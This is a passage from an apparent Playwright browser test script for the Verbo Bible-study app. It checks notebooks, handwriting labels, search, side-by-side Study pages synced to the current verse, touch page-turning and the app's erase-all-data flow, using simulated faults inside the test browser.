 p.get_by_role('button',name='Options for Sermons').click();p.get_by_role('button',name='Delete notebook').click();p.wait_for_function("document.querySelector('.nbsg').innerText.includes('Advent')");assert cv()[:2]==['My notebook 2 notes','Advent 1 note'],cv();p.get_by_role('button',name='Undo').click();p.wait_for_function("document.querySelector('.nbsg')&&document.querySelector('.nbsg').innerText.includes('Sermons')");assert 'Sermons 2 notes' in cv(),cv()
 p.wait_for_timeout(400);p.get_by_role('button',name='Options for Sermons').click();p.get_by_role('button',name='See all notes in a list').click();p.locator('.jnf .jnfr',has_text='s1').wait_for();p.get_by_role('button',name='Back to Notebooks').click();p.locator('.nbsg').wait_for();p.get_by_role('tab',name='List').click();p.locator('.jnf .jnfr',has_text='Sermons').wait_for();assert p.evaluate("localStorage.getItem('verbo-nbsh')");print('Shelf: covers, last open note, cover, new, delete with Undo, list',flush=True);c.close()
 # Words for handwriting: added in a note and in a margin, found in Search, Journal and after a restart, gone with the writing
 c,p=init(b,'white',390);p.evaluate("""()=>new Promise(r=>__vbApp.setState({notes:[{id:'h1',kind:'note',title:'',autoTitle:true,html:'<figure class="ndraw nink" contenteditable="false" data-w="436" data-p="33" data-n="2" style="--n:2"><svg viewBox="0 0 436 66"><g fill="none"><g><path class="k-ink" d="M20 20l60 5" stroke-width="2"></path></g></g></svg></figure><p><br></p>',body:'',createdAt:2,updatedAt:2}]},r))""")
 opn=lambda:(p.evaluate("__vbApp.goTab('notes')"),p.wait_for_function("__vbApp.state.tab=='notes'"),p.wait_for_timeout(600),p.evaluate("__vbApp.push('note',{edit:Object.assign({},__vbApp.state.notes.find(n=>n.id=='h1'))})"),p.locator('.ned figure.nink').first.wait_for(),p.wait_for_timeout(500));opn()
 p.get_by_role('button',name='More',exact=True).click();p.get_by_role('menuitem',name='Words for handwriting').click();p.get_by_role('textbox',name='What piece 1 says').fill('zerubbabelish "plumb" & line');p.get_by_role('dialog',name='Words for handwriting').get_by_role('button',name='Done').click();p.wait_for_function("__vbApp.state.nedStatus=='Saved'&&(__vbApp.state.notes[0].html||'').includes('zerubbabelish')");assert p.evaluate("__vbApp.state.notes[0].title")=='zerubbabelish "plumb" & line'
 p.locator('.ned-page .hd').get_by_role('button',name='Back',exact=True).click();p.wait_for_function("!__vbApp.state.stack.length")
 p.evaluate("__vbApp.openPassage('Daniel',5)");p.wait_for_function("__vbApp.state.ch==5");p.evaluate("__vbApp.mbOpen()");p.wait_for_function("__vbApp._mb&&__vbApp._mb.rkey");p.evaluate("(()=>{const m=__vbApp._mb;m.first=false;m.rec.ink[0].push({i:'t1',t:'pen',c:'ink',w:2,p:[330,60,350,70,370,62]});m.dirty();m.panel('set')})()");p.get_by_role('button',name='Words for handwriting').click();p.get_by_role('textbox',name='Words for handwriting').fill('belshazzarish feast');p.locator('.mb-pan').get_by_role('button',name='Done').click();p.wait_for_timeout(900);p.reload();p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.wait_for_timeout(900)
 def srch(q):
  p.evaluate("(()=>{const a=__vbApp;a.setState({stack:[],overlay:null});a.goTab('search')})()");p.wait_for_function("__vbApp.state.tab=='search'");p.locator('.srtop input').fill(q);p.keyboard.press('Enter');r=p.locator('section[aria-label=Notes] .xrow');r.first.wait_for(state='attached',timeout=30000);return r
 r=srch('plumb');assert r.count()==1 and 'Handwriting: zerubbabelish' in r.first.inner_text() and r.locator('.hwp svg path').count()==1,r.first.inner_text();r=srch('belshazzarish');assert r.count()==1 and 'Margin Bible' in r.first.inner_text(),r.first.inner_text();r.first.click();p.wait_for_function("__vbApp._mb&&__vbApp._mb.c==5&&__vbApp._mb.rec&&__vbApp._mb.rec.wd=='belshazzarish feast'")
 p.evaluate("(()=>{const m=__vbApp._mb;m.rec.ink[0]=[{i:'t2',t:'hl',c:'yellow',w:14,p:[20,60,80,60]}];m.dirty()})()");p.wait_for_timeout(900);p.reload();p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.wait_for_timeout(900);p.evaluate("(()=>{const a=__vbApp;a.setState({stack:[],overlay:null});a.mbItems()})()");p.wait_for_timeout(600);assert p.evaluate("__vbApp.mbItems().map(x=>x.mb.tx).join()")=='',p.evaluate("__vbApp.mbItems()")
 opn();p.evaluate("(()=>{__vbApp._nedEl.querySelector('figure.nink').remove();__vbApp._nedEl.lastElementChild.textContent='left';__vbApp.nedSave()})()");p.wait_for_timeout(500);assert 'data-say' not in p.evaluate("__vbApp.state.notes.find(n=>n.id=='h1').html");print('Words for handwriting: note, margin, Search, gone with the writing',flush=True);c.close()
 # Home Screen advice only on an iPhone in a tab; the tip never covers the New menu; Start shows the chapter from its top; pictures that can't load say so
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce',user_agent='Mozilla/5.0 (iPhone; CPU iPhone OS 18_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Mobile/15E148 Safari/604.1');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)));p.goto(URL);p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.wait_for_timeout(700)
 g=p.locator('section[aria-label="Getting started"]');g.get_by_text('Add Verbo to your Home Screen').click();q=p.get_by_role('dialog',name='Add Verbo to your Home Screen');q.get_by_text('Open as Web App').wait_for();assert not q.get_by_role('button',name='Go to backup').count();q.get_by_role('button',name='Done').click();q.wait_for(state='detached');assert g.locator('.hqs').count()==4;g.get_by_role('button',name='Hide').click();g.wait_for(state='detached')
 p.evaluate("localStorage.setItem('verbo-addhs',Date.now()-15*864e5)");p.evaluate("new Promise(r=>__vbApp.setState({notes:[{id:'z',title:'z',html:'<p>z</p>',body:'z',createdAt:1}]},r))");assert g.locator('.hqs').count()==1;g.locator('.hqs').click();q.get_by_role('button',name='Go to backup').click();p.wait_for_function("__vbApp.state.stack.join()=='offline'");p.evaluate("__vbApp.back()");p.wait_for_timeout(400)
 p.get_by_role('button',name='Start',exact=True).first.click();p.wait_for_function("__vbApp.state.tab=='read'");p.wait_for_timeout(1500);y=p.evaluate("[...document.querySelectorAll('.rscroll [data-chh]')].find(e=>e.dataset.chh=='John 1').getBoundingClientRect().top");assert 40<y<140,('the title is on the page',y)
 p.evaluate("__vbApp.toastAct('Hold Journal below to add a note, devotion or plan','OK',()=>{})");p.evaluate("__vbApp.goTab('notes')");p.wait_for_function("!__vbApp.state.toast");p.route('**/data/**/*.webp',lambda r:r.abort());p.evaluate("__vbApp.push('media')");p.get_by_text('Some pictures need internet').wait_for();p.unroute('**/data/**/*.webp');p.evaluate("window.dispatchEvent(new Event('online'))");p.wait_for_function("!document.querySelector('img.imgx')&&!__vbApp.state.imgBad");c.close()
 c,p=init(b,'white',390,fresh=True);assert not p.get_by_text('Add Verbo to your Home Screen').count() and not p.evaluate("document.body.innerHTML.includes('Cell groups')");print('Home Screen advice, tip, Start, pictures without internet',flush=True);c.close()
 # The same notebook on a phone: one page, narrow margins, tools folded; in the plain look the empty rows above handwriting are gone
 print('Notebook on a phone: one page, turning, tools, no gaps in the plain look')
 c,p=init(b,'white',390);p.evaluate("""()=>new Promise(r=>__vbApp.setState({notes:[{id:'q1',kind:'note',title:'First',html:'<h2>One</h2><p>Text</p><figure class="ndraw nink nink-s" contenteditable="false" data-w="436" data-p="33" data-n="3" style="--n:3"><svg viewBox="0 0 436 99"><g></g></svg></figure><h2>Two</h2><figure class="ndraw nink" contenteditable="false" data-w="436" data-p="33" data-n="2" style="--n:2"><svg viewBox="0 0 436 66"><g fill="none"><g><path class="k-ink" d="M20 20l60 10" stroke-width="2"></path></g></g></svg></figure>'+'<p>A line that goes on for a while, so that it takes two rows on a phone.</p>'.repeat(16),body:'Text',createdAt:2,updatedAt:2}]},r))""")
 p.evaluate("__vbApp.goTab('notes')");p.wait_for_function("__vbApp.state.tab=='notes'");p.wait_for_timeout(700);p.evaluate("__vbApp.push('note',{edit:Object.assign({},__vbApp.state.notes[0])})");p.locator('.ned figure.nink').first.wait_for(state='attached');p.wait_for_timeout(500);assert not p.locator('.ned figure.nink-s').is_visible() and p.locator('.ned figure.nink').nth(1).is_visible()
 h=p.evaluate("(()=>{const r=document.querySelector('.ned-page .hd').getBoundingClientRect();return Math.max(...[...document.querySelectorAll('.ned-page .hd button')].map(b=>b.getBoundingClientRect().right))-r.right})()");assert h<=0,('the buttons at the top must fit',h)
 p.get_by_role('button',name='Open as a notebook').click();p.wait_for_function("document.querySelector('.nbk-p .nbk svg')");p.wait_for_timeout(600);assert p.locator('.ned figure.nink-s').is_visible()
 assert p.evaluate("[...__vbApp._nedEl.children].every(x=>{const g=__vbApp.nbkGeo(),r=x.getBoundingClientRect(),b=x.closest('.ned-body').getBoundingClientRect();return Math.abs((r.top-b.top)/g.lh%1-.5)>.45})"),'text must stand on the lines';assert p.evaluate("[__vbApp.nbkGeo().c,__vbApp.nbkUsed()>1]")==[1,True]
 assert p.evaluate("[...document.querySelectorAll('.nbk-on>.hd button,.nbk-on>.ned-bar button,.nbk-n')].filter(b=>b.offsetWidth).every(b=>{const r=b.getBoundingClientRect();return r.left>=0&&r.right<=390&&r.bottom<=innerHeight})")
 p.get_by_role('button',name=re.compile('Next page$')).click();p.wait_for_function("__vbApp.state.nbkP==1");p.wait_for_timeout(900);p.get_by_role('button',name='Show all the tools').click();p.get_by_role('button',name='Write by hand on the page').click();p.locator('.nbk-p>.inkh .mb-wb').wait_for();p.wait_for_timeout(400);w=p.locator('.nbk-p>.inkh .mb-wb').bounding_box();e=p.get_by_role('button',name='Back to typing').bounding_box();assert w['x']>=0 and w['x']+w['width']<=390 and e['x']+e['width']<=w['x']+w['width'],(w,e);p.get_by_role('button',name='Back to typing').click()
 # the page follows the finger: a short swipe turns, a small slow one falls back, up and down does nothing; the hand among the pens turns and never writes
 drag="""async([x0,y0,x1,y1,ms])=>{const e=document.elementFromPoint(x0,y0),m=(x,y)=>[new Touch({identifier:1,target:e,clientX:x,clientY:y})],f=(t,L)=>e.dispatchEvent(new TouchEvent(t,{bubbles:true,cancelable:true,touches:t=='touchend'?[]:L,changedTouches:L}));f('touchstart',m(x0,y0));for(let i=1;i<=8;i++){await new Promise(r=>setTimeout(r,ms/8));f('touchmove',m(x0+(x1-x0)*i/8,y0+(y1-y0)*i/8))}const up=!!document.querySelector('.nbk-w');f('touchend',m(x1,y1));return up}"""
 p.emulate_media(reduced_motion='no-preference');at=lambda n:p.wait_for_function("n=>__vbApp.state.nbkP==n&&!document.querySelector('.nbk-w')",arg=n);p.evaluate("__vbApp.setState({nbkP:0})");at(0)
 assert p.evaluate(drag,[300,400,230,404,120]) and (at(1) or True);p.evaluate(drag,[300,400,276,402,900]);at(1);assert not p.evaluate(drag,[300,300,285,480,200]);at(1);p.evaluate(drag,[80,400,190,400,160]);at(0)
 p.evaluate("__vbApp.nkStart()");p.get_by_role('button',name=re.compile('^Hand')).click();n=p.locator('.ned figure.nink svg>g:last-of-type>g').count();b0=p.locator('.ned figure.nink').nth(1).bounding_box();p.mouse.move(b0['x']+100,b0['y']+10);p.mouse.down();p.mouse.move(b0['x']+160,b0['y']+20);p.mouse.up();assert p.locator('.ned figure.nink svg>g:last-of-type>g').count()==n;p.evaluate(drag,[300,b0['y']+12,210,b0['y']+14,120]);at(1);p.evaluate("__vbApp.setState({nbkP:0})");at(0);p.locator('.pbh .tl').first.click();b0=p.locator('.ned figure.nink').nth(1).bounding_box();p.mouse.move(b0['x']+100,b0['y']+10);p.mouse.down();p.mouse.move(b0['x']+160,b0['y']+20);p.mouse.up();assert p.locator('.ned figure.nink svg>g:last-of-type>g').count()==n+1;p.evaluate("__vbApp.nkOff()");p.wait_for_timeout(300)
 p.get_by_role('button',name='More',exact=True).click();p.get_by_role('menuitem',name='Plain look').click();p.wait_for_function("!document.documentElement.hasAttribute('data-nbk')");c.close()
 # A shape can change after it is drawn, in Drawing and on the page; two pages side by side keep to the same verse
 print('Shapes recolored after drawing; the other side follows the verse')
 c,p=init(b,'white',390);p.evaluate("""()=>new Promise(r=>__vbApp.setState({notes:[{id:'q1',kind:'note',title:'First',html:'<p>Text</p><figure class="ndraw nink" contenteditable="false" data-w="436" data-p="33" data-n="3" style="--n:3"><svg viewBox="0 0 436 99"><g fill="none"><g><path class="k-ink" d="M20 20l60 5" stroke-width="2"></path></g></g></svg></figure><p>After</p>',body:'Text',createdAt:2,updatedAt:2}]},r))""")
 p.evaluate("__vbApp.goTab('notes')");p.wait_for_function("__vbApp.state.tab=='notes'");p.wait_for_timeout(700);p.evaluate("__vbApp.push('note',{edit:Object.assign({},__vbApp.state.notes[0])})");p.locator('.ned figure.nink').first.wait_for();p.wait_for_timeout(500)
 gap=p.evaluate("(()=>{const f=__vbApp._nedEl.querySelector('figure.nink'),g=f.querySelector('g>g').getBoundingClientRect(),q=[...__vbApp._nedEl.children].find(x=>x.textContent=='After');return q.getBoundingClientRect().top-g.bottom})()");assert 0<gap<45,('no empty rows below handwriting',gap);assert 'margin' not in p.evaluate("__vbApp._nedEl.innerHTML")
 ln=lambda x,y,x2,y2:(p.mouse.move(x,y),p.mouse.down(),[p.mouse.move(x+(x2-x)*i/8,y+(y2-y)*i/8) for i in range(1,9)],p.mouse.up(),p.wait_for_timeout(250))
 p.evaluate("__vbApp.nedDrawOpen(null)");p.get_by_role('button',name='Shapes').click();p.locator('.pbh .mb-pan').get_by_role('button',name='Box',exact=True).click();ln(90,250,240,360);st=lambda:p.evaluate("__vbApp._nedDraw.strokes.map(s=>s.c+s.w)");s0=st();assert len(s0)==1
 p.locator('.pbh .mb-cr button').nth(2).click();s1=st();assert len(s1)==1 and s1!=s0,(s0,s1);ln(100,450,250,520);p.mouse.click(90,300);p.wait_for_timeout(250);assert len(st())==2;p.locator('.pbh .mb-cr .crw button').last.click();s2=st();assert s2[0]!=s1[0] and s2[1]==s0[0],(s0,s1,s2);p.get_by_role('button',name='Undo stroke').first.click();assert st()==[s1[0],s0[0]],st();c.close()
 c,p=init(b,'white',1180);p.evaluate("""()=>new Promise(r=>__vbApp.setState({notes:[{id:'q1',kind:'note',title:'First',html:'<p>Text</p><figure class="ndraw nink" contenteditable="false" data-w="436" data-p="33" data-n="3" style="--n:3"><svg viewBox="0 0 436 99"><g fill="none"><g><path class="k-ink" d="M20 20l60 0" stroke-width="2"></path></g></g></svg></figure><p>After</p>',body:'Text',createdAt:2,updatedAt:2}]},r))""")
 p.evaluate("__vbApp.goTab('notes')");p.wait_for_function("__vbApp.state.tab=='notes'");p.wait_for_timeout(700);p.evaluate("__vbApp.push('note',{edit:Object.assign({},__vbApp.state.notes[0])})");p.locator('.ned figure.nink').first.wait_for();p.wait_for_timeout(500);p.evaluate("__vbApp.nkStart()");p.wait_for_timeout(500);p.get_by_role('button',name='Shapes').click();p.locator('.pbh .mb-pan').get_by_role('button',name='Circle',exact=True).click()
 q=p.evaluate("(()=>{const e=__vbApp._nedEl.querySelector('figure.nink path'),m=e.getScreenCTM();return [50*m.a+m.e,20*m.d+m.f]})()");p.mouse.click(*q);p.wait_for_timeout(250);assert p.locator('.ned g.nk-on').count()==1;p.locator('.pbh .mb-cr button').nth(3).click();k=lambda:p.evaluate("__vbApp._nedEl.querySelector('figure.nink g>g>path').getAttribute('class')");assert k()!='k-ink';k1=k();p.evaluate("__vbApp.nkOff()");p.wait_for_function("k=>__vbApp.state.notes[0].html.includes(k)",arg=k1);assert 'nk-on' not in p.evaluate("__vbApp.state.notes[0].html");c.close()
 c,p=init(b,'white',1180);p.evaluate("__vbApp.openPassage('Psalms',119)");p.locator('.rscroll [data-v=\"150\"]').first.wait_for(state='attached');p.evaluate("window.__sb.open()");p.wait_for_function("(()=>{const w=[...document.querySelectorAll('iframe')].map(f=>f.contentWindow).find(w=>w.__vbApp&&w.__vbApp.state.notes);return !!w})()");f=[x for x in p.frames if x.name=='verbo-side-2'][0];f.wait_for_timeout(1500);f.evaluate("__vbApp.setState({stack:[],overlay:null});__vbApp.openPassage('Psalms',119)");f.locator('.rscroll [data-v=\"150\"]').first.wait_for(state='attached');p.evaluate("window.__sb.set('same')");p.wait_for_timeout(1800)
 X="(()=>{const s=document.querySelector('.rscroll'),t=s.getBoundingClientRect().top+66;for(const e of s.querySelectorAll('[data-v]:not([data-i])'))if(e.getBoundingClientRect().bottom>t)return +e.dataset.v})()"
 for x,d in ((300,500),(900,-300)):
  v0=p.evaluate(X);p.mouse.move(x,400);[(p.mouse.wheel(0,d),p.wait_for_timeout(60)) for _ in range(6)];p.wait_for_timeout(1600);v,w=p.evaluate(X),f.evaluate(X);assert abs(v-w)<=2 and v!=v0,('both sides on the same verse',v0,v,w)
 c.close()
 # a passage was opened but isn't drawn yet: endless reading must not take the old chapter on the screen for the one being read (v362)
 c,p=init(b,'white',390);p.evaluate("__vbApp.openPassage('Daniel',5,20)");p.locator('.rscroll .verse[data-v="20"]').first.wait_for();p.wait_for_timeout(1500)
 sw=lambda ch:p.evaluate("""ch=>{const a=__vbApp,sc=document.querySelector('.rscroll'),was=a.state,o=a.infSwitch,L=[];sc._infUser=1;a.infSwitch=(b,c)=>L.push(b+' '+c);a.state=Object.assign({},was,{ch:ch});if(ch===5)sc._infK='Daniel 5';a.infCheck(sc);a.state=was;a.infSwitch=o;return L}""",ch)
 assert sw(6)==[],('a chapter that is just being opened stays the open one',sw(6));assert p.evaluate("(()=>{const a=__vbApp,sc=document.querySelector('.rscroll');return a.infAt(sc)})()")=='Daniel 5';c.close()
 # Safari's engine can start the right page with its clock standing still: the left page sees it and loads it again, with what it was asked to show (v362)
 c=b.new_context(viewport={'width':1180,'height':820},service_workers='block');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)));p.add_init_script("localStorage.setItem('verbo-welcomed','1');if(window.name==='verbo-side-2'&&!top.__dead){top.__dead=1;window.setTimeout=()=>0;window.requestAnimationFrame=()=>0}")
 p.goto(URL,wait_until='domcontentloaded');p.locator('.hqx .hqc').wait_for();p.evaluate("__vbApp.openPassage('Daniel',5,23)");p.wait_for_timeout(900);p.evaluate("window.__sb.open(__sb.snap(__vbApp))");p.wait_for_function("window.__sb.tries===1");p.wait_for_function("(()=>{const w=document.querySelector('iframe').contentWindow;return w.__vbApp&&w.__vbApp.state.tab==='read'&&w.__vbApp.state.book==='Daniel'&&w.__vbApp.state.ch===5&&!w.document.getElementById('vb-boot')})()",timeout=30000);p.wait_for_timeout(4200);assert p.evaluate("window.__sb.tries")==1;c.close()
 # Study as a page beside the Bible: it follows the verse both ways, waits for a note being written, comes back after swapping, reloading and closing
 c=b.new_context(viewport={'width':1180,'height':820},timezone_id='Asia/Manila',reduced_motion='reduce',service_workers='block',has_touch=True);p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1')");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqx .hqc').wait_for();p.evaluate("__vbApp.openPassage('Daniel',5,23)");p.locator('.rscroll [data-v="23"]').first.wait_for();p.wait_for_timeout(900)
 P2="document.querySelector('iframe').contentWindow.__vbApp";F=p.frame_locator('iframe[title="Right page"]');p.evaluate("__vbApp.setState({studyV:23,studyScope:'verse',studyTab:'comm',overlay:'study'})");p.get_by_role('button',name='Show Study beside the Bible').click()
 at0=lambda v,ch=5,w='right':p.wait_for_function("([w,c,v])=>{const s=(w=='right'?document.querySelector('iframe').contentWindow:window).__vbApp.state;return s.overlay==='study'&&s.ch===c&&+s.studyV===v}",arg=[w,ch,v])
 def at(v,ch=5,w='right'):
  try: at0(v,ch,w)
  except Exception as e: raise AssertionError(('Study should be at',ch,v,'and is',p.evaluate("["+P2+".state.overlay,"+P2+".state.ch,"+P2+".state.studyV,"+P2+"._stPend,__vbApp.state.ch,__vbApp._vTop]"))) from e
 F.locator('.sheet.stfp[aria-label=Study]').wait_for(timeout=30000);at(23);assert p.locator('.sbs-h2 .sbs-t').inner_text()=='Study \u00B7 Daniel 5:23' and p.evaluate(P2+'.state.studyTab')=='comm' and not F.locator('.scrim').count();z=F.locator('.sheet.stfp').bounding_box();assert abs(z['y']-44)<2 and abs(z['height']-776)<2,z;p.wait_for_timeout(1300)
 p.mouse.move(300,450);[(p.mouse.wheel(0,-250),p.wait_for_timeout(50)) for _ in range(4)];p.wait_for_timeout(900);p.wait_for_function('__vbApp._vTop.v<23&&__vbApp._vTop.v===+'+P2+'.state.studyV');p.wait_for_timeout(500);v=p.evaluate(P2+'.state.studyV');assert p.evaluate(P2+'.state.studyTab')=='comm'
 [F.get_by_role('button',name='Next verse').click() for _ in range(4)];at(v+4);p.wait_for_function("v=>{const q=document.querySelector('.rscroll [data-v=\"'+v+'\"]:not([data-i])').getBoundingClientRect();return q.top>80&&q.top<innerHeight-40}",arg=v+4);p.evaluate("__vbApp.openPassage('Daniel',5,30)");at(30)
 # the first news of an opened chapter already names the verse: the second message (a moment later) is held back here, as on a slow phone (v351)
 p.evaluate("()=>{const a=__vbApp;a.sbStP=()=>null;a.openPassage('Daniel',6,16);setTimeout(()=>{delete a.sbStP},300)}");at(16,6);p.evaluate("__vbApp.openPassage('Daniel',5,30)");at(30);p.wait_for_timeout(900)
 F.get_by_role('button',name='Note',exact=True).click();F.locator('textarea').first.fill('Beside the Bible');p.evaluate("__vbApp.openPassage('Daniel',6,16)");p.wait_for_timeout(700);assert p.evaluate("["+P2+".state.overlay,"+P2+".state.ch]")==['qnote',5];p.wait_for_timeout(1100);p.evaluate(P2+".sbFollow('Daniel',6)");p.wait_for_timeout(400);assert p.evaluate(P2+'._stPend')[:3]==['Daniel',6,16],('late news keeps the waiting verse',p.evaluate(P2+'._stPend'));F.get_by_role('button',name='Done',exact=True).first.click();at(16,6);assert p.evaluate(P2+".state.notes.map(n=>n.ref+' '+n.body)")==['Daniel 5:30 Beside the Bible']
 p.evaluate("(q=>{q.sbStudy('Daniel',6,20);q.sbFollow('Daniel',6)})("+P2+")");at(20,6);p.wait_for_timeout(500);at(20,6);p.evaluate(P2+".sbStudy('Daniel',6,16)");at(16,6)
 F.locator('.pnr').first.click();F.locator('.uhtml.cmh').first.wait_for();assert F.locator('.uhtml.cmh').first.evaluate("e=>getComputedStyle(e).display")=='block';F.get_by_role('button',name='Back to Study').click();at(16,6)
 p.evaluate(P2+".openPassage('John',3,16)");at(16,3);p.wait_for_function("__vbApp.state.book==='John'&&__vbApp.state.ch===3&&!__vbApp.stPage()")
 swap=lambda:(p.locator('.sbs-h1 .sbs-l').click(),p.get_by_role('menuitem',name='Move this page to the right').click());swap();at(16,3,'left');p.wait_for_timeout(2700);swap();at(16,3);p.wait_for_timeout(900);p.reload(wait_until='domcontentloaded');F.locator('.sheet.stfp').wait_for(timeout=30000);at(16,3)
 F.locator('.sh-title').first.click();p.locator('.sbs-r button',has_text='Read').click();p.wait_for_function("!"+P2+".stPage()");p.locator('.sbs-h1 .sbs-l').click();p.get_by_role('menuitem',name=re.compile('^Show Study')).click();F.locator('.sheet.stfp').wait_for();p.wait_for_timeout(1400)
 p.locator('.sbs-h1 .sbs-x').click();p.locator('.sbs').wait_for(state='detached');p.wait_for_function("!__vbApp.state.stPg&&__vbApp.state.overlay==='study'");p.keyboard.press('Escape');p.locator('.sheet[aria-label=Study]').wait_for(state='detached')
 print('Study as a page beside the Bible',flush=True);c.close()
 # two pages side by side keep one copy of the data, and nothing changes that copy
 c,p=init(b,'white',1180);p.evaluate("Promise.all([__vbApp.nedFact(),__vbApp.stVix(),__vbShare.lex()]).then(()=>1)");p.evaluate("()=>{window.__K=new Map();for(const n of['get','full']){const f=__vbShare[n];__vbShare[n]=r=>f(r).then(o=>{if(!__K.has(n+r))__K.set(n+r,[o,JSON.stringify(o)]);return o})}}")
 got=[];p.on('request',lambda r:got.append(r.url) if r.frame!=p.main_frame else None);p.evaluate("window.__sb.open()");p.wait_for_function("(()=>{const w=document.querySelector('iframe[title=\"Right page\"]');return !!(w&&w.contentWindow.__vbApp)})()",timeout=30000)
 f=[x for x in p.frames if 'side=2' in x.url][-1];p.wait_for_timeout(1500);f.evaluate("__vbApp.openPassage('Daniel',5)");f.locator('.rscroll [data-v="5"]').first.wait_for(state='attached',timeout=30000);f.evaluate("Promise.all([__vbApp.nedFact(),__vbApp.stVix()]).then(()=>1)")
 for st in ("{studyV:2,studyScope:'verse',studyTab:'people',overlay:'study'}","{studyTab:'topics'}","{overlay:null,stack:['themes']}","{stack:['things']}","{stack:['people']}"): f.evaluate("__vbApp.setState("+st+")");p.wait_for_timeout(1200)
 assert f.evaluate("__vbApp._fx===parent.__vbApp._fx&&__vbApp._vix===parent.__vbApp._vix&&__vbApp._fx.list.length>3000"),'the right page has its own names';dup=[u for u in got if re.search(r'data/(lex/|bsb/|fact|vix|who|prof|embed)',u)];assert not dup,('loaded twice',dup)
 ch=p.evaluate("[...__K].filter(([k,v])=>JSON.stringify(v[0])!==v[1]).map(x=>x[0])");assert not ch,('shared data was changed',ch);assert p.evaluate("__K.size")>3;c.close()
 # Erase Verbo: only this version goes, a second window saves nothing back, and the address alone erases nothing
 c=b.new_context(viewport={'width':390,'height':844},reduced_motion='reduce');p=c.new_page();p.set_default_timeout(40000);er=[];p.on('pageerror',lambda e:er.append(str(e)[:200]));p.goto(URL);p.locator('.hqx .hqc').wait_for();p.wait_for_function('__vbApp.state.notesReady===true');p.wait_for_timeout(800)
 p.evaluate("""async()=>{['verbo2.marks.v1','verbo.home.v1','verbo-john-pilot-v6'].forEach(k=>localStorage.setItem(k,'old'));await caches.open('verbo2-audio').then(c=>c.put('/x',new Response('a')));await new Promise(r=>{const q=indexedDB.open('verbo2-data',1);q.onupgradeneeded=()=>q.result.createObjectStore('n').put('old','k');q.onsuccess=()=>{q.result.close();r()}});const t=Date.now();__vbApp.setState({notes:[1,2].map(i=>({id:'n'+i,kind:'note',title:'Note '+i,body:'body',html:'<p>body</p>',createdAt:t,updatedAt:t,ref:'John 3:1'})),hl:{'John|3|1':'gold'}})}""");p.wait_for_timeout(4000)
 q=c.new_page();q.on('pageerror',lambda e:er.append(str(e)[:200]));q.goto(URL);q.wait_for_function("window.__vbApp&&__vbApp.state.notes&&__vbApp.state.notes.length===2")
 p.evaluate("__vbApp.setState({stack:['offline']})");p.get_by_role('button',name='Erase Verbo from this phone').click();assert 'Notes and devotions' in p.locator('.erl').inner_text();p.get_by_role('button',name='Erase without a new backup').click();X=p.get_by_role('button',name='Erase everything');I=p.get_by_label('Type erase to go on');I.fill('eras');I.press('Enter');assert X.is_disabled();I.fill('Erase ');X.click()
 p.get_by_role('heading',name='Verbo is erased').wait_for();q.get_by_role('heading',name='Verbo is erased').wait_for();p.wait_for_timeout(2500)
 s=p.evaluate("""async()=>{const n=x=>new Promise(r=>{const q=indexedDB.open(x);q.onsuccess=()=>{const d=q.result,s=[...d.objectStoreNames];let c=0;const t=d.transaction(s);s.forEach(y=>{const z=t.objectStore(y).count();z.onsuccess=()=>c+=z.result});t.oncomplete=()=>{d.close();r(c)}}});return [Object.keys(localStorage).sort().join(),Object.keys(sessionStorage).length,(await caches.keys()).join(),(await navigator.serviceWorker.getRegistrations()).length,await n('verbo-lib'),await n('verbo2-data')]}""")
 assert s==['vb-gone,verbo-john-pilot-v6,verbo.home.v1,verbo2.marks.v1',0,'verbo2-audio',1,0,1],('erased',s)
 p.get_by_role('button',name='Start again').click();p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady===true");p.wait_for_function("(async()=>{const n=(await caches.keys()).find(x=>x.includes('verbo-v3-shell'));return !!n&&!!(await (await caches.open(n)).match('./app.js'))})()");assert p.evaluate("__vbApp.state.notes.length")==0;p.evaluate("localStorage.setItem('verbo-me','{}');localStorage.setItem('vb-gone','5')");p.goto(URL.rstrip('/')+'/erase.html');p.get_by_role('heading',name='Nothing was erased').wait_for();assert p.evaluate("localStorage.getItem('verbo-me')")=='{}' and not [x for x in er if not noise(x)],er
 # an erased window tells the truth when something is left, and another version's file is never given out as this one's
 p.evaluate("(async()=>{Object.keys(localStorage).forEach(k=>{if(/^verbo-(?!john)/.test(k))localStorage.removeItem(k)});localStorage.setItem('vb-gone',String(Date.now()-60000));await caches.open('verbo-v3-left')})()");p.reload();p.get_by_role('heading',name='Not everything was erased').wait_for()
 p.goto(URL);p.wait_for_function("navigator.serviceWorker.controller&&window.__vbApp&&__vbApp.state.notesReady===true");p.wait_for_function("(async()=>{const n=(await caches.keys()).find(x=>x.includes('verbo-v3-shell'));return !!n&&!!(await (await caches.open(n)).match('./app.js'))})()")
 # chrome only: safari.py asks the same with the server gone
 c.set_offline(True);now=p.evaluate("new URL(document.querySelector('script[src*=\"app.js?v=\"]').src).searchParams.get('v')");assert p.evaluate("v=>Promise.all(['./app.js?v='+v,'./app.js?v=1'].map(u=>fetch(u).then(r=>r.ok,()=>false)))",now)==[True,False];c.set_offline(False)
 # chrome only ends
 # no answer about other windows is not the same as none: it asks first
 p.evaluate("localStorage.setItem('verbo-me','{}')");p.add_init_script("if(/erase/.test(location.pathname)){const P=ServiceWorker.prototype.postMessage;ServiceWorker.prototype.postMessage=function(m,x){if(m&&m.type==='who'&&!window.__say)return;return P.call(this,m,x)}}");p.evaluate('__vbApp.erRun()');p.get_by_role('heading',name='Close your other Verbo windows').wait_for();p.get_by_text('couldn\u2019t check if another window').wait_for();assert p.evaluate("localStorage.getItem('verbo-me')")=='{}';p.evaluate('window.__say=1');p.get_by_role('button',name='Try again').click();p.get_by_role('heading',name='Verbo is erased').wait_for();assert p.evaluate("localStorage.getItem('verbo-me')") is None
 c.close();c=b.new_context(viewport={'width':390,'height':844},reduced_motion='reduce');p=c.new_page();p.set_default_timeout(40000)
